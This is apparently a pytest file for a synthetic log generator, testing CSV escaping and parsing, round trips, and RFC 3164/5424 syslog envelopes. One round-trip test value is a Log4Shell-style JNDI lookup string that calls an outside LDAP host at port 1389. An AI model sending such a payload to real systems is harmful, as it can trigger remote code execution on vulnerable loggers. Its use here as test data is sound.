"""CSV body, RFC 3164 envelope and the CSV parser (the inverse of the formatter)."""

from __future__ import annotations

import random
from datetime import UTC, datetime
from typing import Any

import pytest

from synthlog.env.lab_default import Device
from synthlog.profiles.schema import CsvBody, Envelope, Profile
from synthlog.render.engine import Engine
from synthlog.render.formats import envelope as envelope_format
from synthlog.render.formats.csv import CsvItem, format_csv
from synthlog.validate.parsers import envelope
from synthlog.validate.parsers.csv import CsvParseError, parse_csv

WHEN = datetime(2026, 12, 4, 7, 5, 9, tzinfo=UTC)
DEVICE = Device(id="pa-lab-01", hostname="PA-LAB-01", serial="013200000001", source_ip="192.0.2.5")
ACTIVITY: dict[str, Any] = {"src.ip": "198.51.100.1", "cve": None}


def csv(values: list[Any], **body: Any) -> str:
    return format_csv(CsvBody(type="csv", **body), [CsvItem("auto", v) for v in values])


def cells(text: str, **body: Any) -> list[tuple[str, bool]]:
    return [(c.value, c.quoted) for c in parse_csv(text, CsvBody(type="csv", **body))]


def make_profile(**overrides: Any) -> Profile:
    data: dict[str, Any] = {
        "id": "acme.box.log",
        "vendor": "Acme",
        "product": "Box",
        "log_type": "log",
        "provenance": {"samples": ["synthlog:samples/x.log"]},
        "format": {"envelope": {"type": "none"}, "body": {"type": "csv"}},
        "fields": [{"name": "a", "const": "1"}, {"name": "b", "const": "x"}],
    }
    data.update(overrides)
    return Profile.model_validate(data)


# --- escaping ---------------------------------------------------------------------------------


def test_plain_values_and_empty_columns_stay_bare():
    assert csv(["a", 1, None, "", True, 2.5]) == "a,1,,,true,2.5"


def test_value_with_comma_is_quoted():
    assert csv(["x", "a,b", "y"]) == 'x,"a,b",y'


def test_value_with_quote_is_quoted_and_doubled():
    assert csv(['say "hi"']) == '"say ""hi"""'


def test_value_with_comma_and_quote():
    assert csv(['a,"b"']) == '"a,""b"""'


@pytest.mark.parametrize("text", [" lead", "trail ", " both ", " "])
def test_leading_or_trailing_space_is_quoted(text):
    assert csv([text]) == f'"{text}"'


def test_inner_space_is_not_quoted():
    assert csv(["two words"]) == "two words"


def test_line_break_is_quoted():
    assert csv(["a\nb"]) == '"a\nb"'


def test_quote_modes_and_field_override():
    body = CsvBody(type="csv", quote_mode="always")
    assert format_csv(body, [CsvItem("auto", "a"), CsvItem("auto", None)]) == '"a",""'
    body = CsvBody(type="csv", quote_mode="never")
    assert format_csv(body, [CsvItem("auto", "a,b")]) == "a,b"
    items = [CsvItem("always", "u"), CsvItem("never", "x,y"), CsvItem("auto", "z")]
    assert format_csv(CsvBody(type="csv"), items) == '"u",x,y,z'


def test_other_separator():
    assert csv(["a,b", "c;d"], sep=";") == 'a,b;"c;d"'


def test_backslash_escape_mode():
    assert csv(['say "hi"', "a\\b,c"], escape_quote="backslash") == '"say \\"hi\\"","a\\\\b,c"'


# --- parser and round trip --------------------------------------------------------------------


def test_parser_reads_quoted_and_empty_cells():
    assert cells('x,"a,b",,"say ""hi""",') == [
        ("x", False),
        ("a,b", True),
        ("", False),
        ('say "hi"', True),
        ("", False),
    ]


def test_parser_keeps_a_stray_quote_inside_a_bare_cell():
    assert cells('ab"cd,e') == [('ab"cd', False), ("e", False)]


@pytest.mark.parametrize("escape", ["double", "backslash"])
@pytest.mark.parametrize(
    "values",
    [
        ["a", "b"],
        ["", "", ""],
        ["x,y", 'q"r', " sp ", "a\\b", "end\\", ",", '"'],
        ["0x1102000", "${jndi:ldap://203.0.113.77:1389/Exploit}", "(KHTML, like Gecko)"],
    ],
)
def test_round_trip(values, escape):
    text = csv(values, escape_quote=escape)
    assert [c[0] for c in cells(text, escape_quote=escape)] == values


def test_parser_errors():
    with pytest.raises(CsvParseError, match="unterminated"):
        cells('a,"open')
    with pytest.raises(CsvParseError, match="separator after closing quote"):
        cells('"a"b,c')


# --- engine ----------------------------------------------------------------------------------


def render(profile: Profile) -> str:
    return Engine(profile, random.Random(1)).render(DEVICE, ACTIVITY, WHEN).line


def test_engine_keeps_every_column_for_omitted_and_excluded_fields():
    fields = [
        {"name": "a", "const": "1"},
        {"name": "b", "const": "x,y", "optional": True, "omit_prob": 1.0},
        {"name": "c", "const": "3"},
        {"name": "d", "from": "activity.src.ip"},
    ]
    assert render(make_profile(fields=fields)) == "1,,3,198.51.100.1"
    short = make_profile(fields=fields, event_types=[{"name": "short", "exclude": ["c"]}])
    assert render(short) == "1,,,198.51.100.1"
    only = make_profile(fields=fields, event_types=[{"name": "only", "include": ["a", "d"]}])
    assert render(only) == "1,,,198.51.100.1"


def test_engine_quotes_values_that_need_it():
    p = make_profile(fields=[{"name": "a", "const": "p,q"}, {"name": "b", "const": 'r"s'}])
    assert render(p) == '"p,q","r""s"'


# --- RFC 3164 envelope --------------------------------------------------------------------------


def test_timestamp_pads_a_single_digit_day_with_a_space():
    assert envelope_format.rfc3164_timestamp(datetime(2026, 12, 4, 7, 5, 9)) == "Dec  4 07:05:09"
    assert envelope_format.rfc3164_timestamp(datetime(2026, 11, 30, 14, 5, 12)) == "Nov 30 14:05:12"


def test_wrap_rfc3164():
    env = Envelope(type="rfc3164", facility=1, severity=6)
    line = envelope_format.wrap(env, 6, "body", when=datetime(2026, 12, 4, 7, 5, 9), hostname="H1")
    assert line == "<14>Dec  4 07:05:09 H1 body"


def test_engine_rfc3164_uses_device_zone_and_hostname():
    dev = DEVICE.model_copy(update={"tz_offset": "+0700"})
    p = make_profile(format={"envelope": {"type": "rfc3164"}, "body": {"type": "csv"}})
    line = Engine(p, random.Random(1)).render(dev, ACTIVITY, WHEN).line
    assert line == "<14>Dec  4 14:05:09 PA-LAB-01 1,x"
    utc = make_profile(
        format={"envelope": {"type": "rfc3164", "timezone": "utc"}, "body": {"type": "csv"}}
    )
    assert (
        Engine(utc, random.Random(1))
        .render(dev, ACTIVITY, WHEN)
        .line.startswith("<14>Dec  4 07:05:09 ")
    )


def test_engine_rfc3164_hostname_override():
    p = make_profile(
        format={
            "envelope": {"type": "rfc3164", "hostname": {"const": "fw-edge"}},
            "body": {"type": "csv"},
        }
    )
    assert render(p) == "<14>Dec  4 07:05:09 fw-edge 1,x"


def test_rfc5424_envelope_in_front_of_a_csv_body():
    p = make_profile(format={"envelope": {"type": "rfc5424"}, "body": {"type": "csv"}})
    assert render(p) == "<14>1 2026-12-04T07:05:09Z PA-LAB-01 - - - 1,x"


def test_envelope_parser_recognises_rfc3164():
    assert envelope.split("<14>Dec  4 07:05:09 H1 1,x") == ("rfc3164", "1,x")
    assert envelope.split("<14>Nov 30 14:05:12 PA-3220-DC 1,x") == ("rfc3164", "1,x")
    assert envelope.split("Apr 9 16:57:36 fw.example.io 1,x") == ("rfc3164", "1,x")  # no PRI
    assert envelope.split("<189>date=2026-01-01 time=10:00:00") == (
        "pri",
        "date=2026-01-01 time=10:00:00",
    )
    assert envelope.split("1,2026/12/04 07:05:09,x") == ("none", "1,2026/12/04 07:05:09,x")


def test_strip_pri_keeps_the_syslog_header():
    assert envelope.strip_pri("<14>Dec  4 07:05:09 H1 1,x") == "Dec  4 07:05:09 H1 1,x"
    assert envelope.strip_pri("1,x") == "1,x"


def test_round_trip_through_the_parsers():
    p = make_profile(
        format={"envelope": {"type": "rfc3164"}, "body": {"type": "csv"}},
        fields=[{"name": "a", "const": "a,b"}, {"name": "b", "const": ' x"y '}],
    )
    split = envelope.split(render(p))
    assert split.type == "rfc3164"
    assert [c.value for c in parse_csv(split.body, CsvBody(type="csv"))] == ["a,b", ' x"y ']
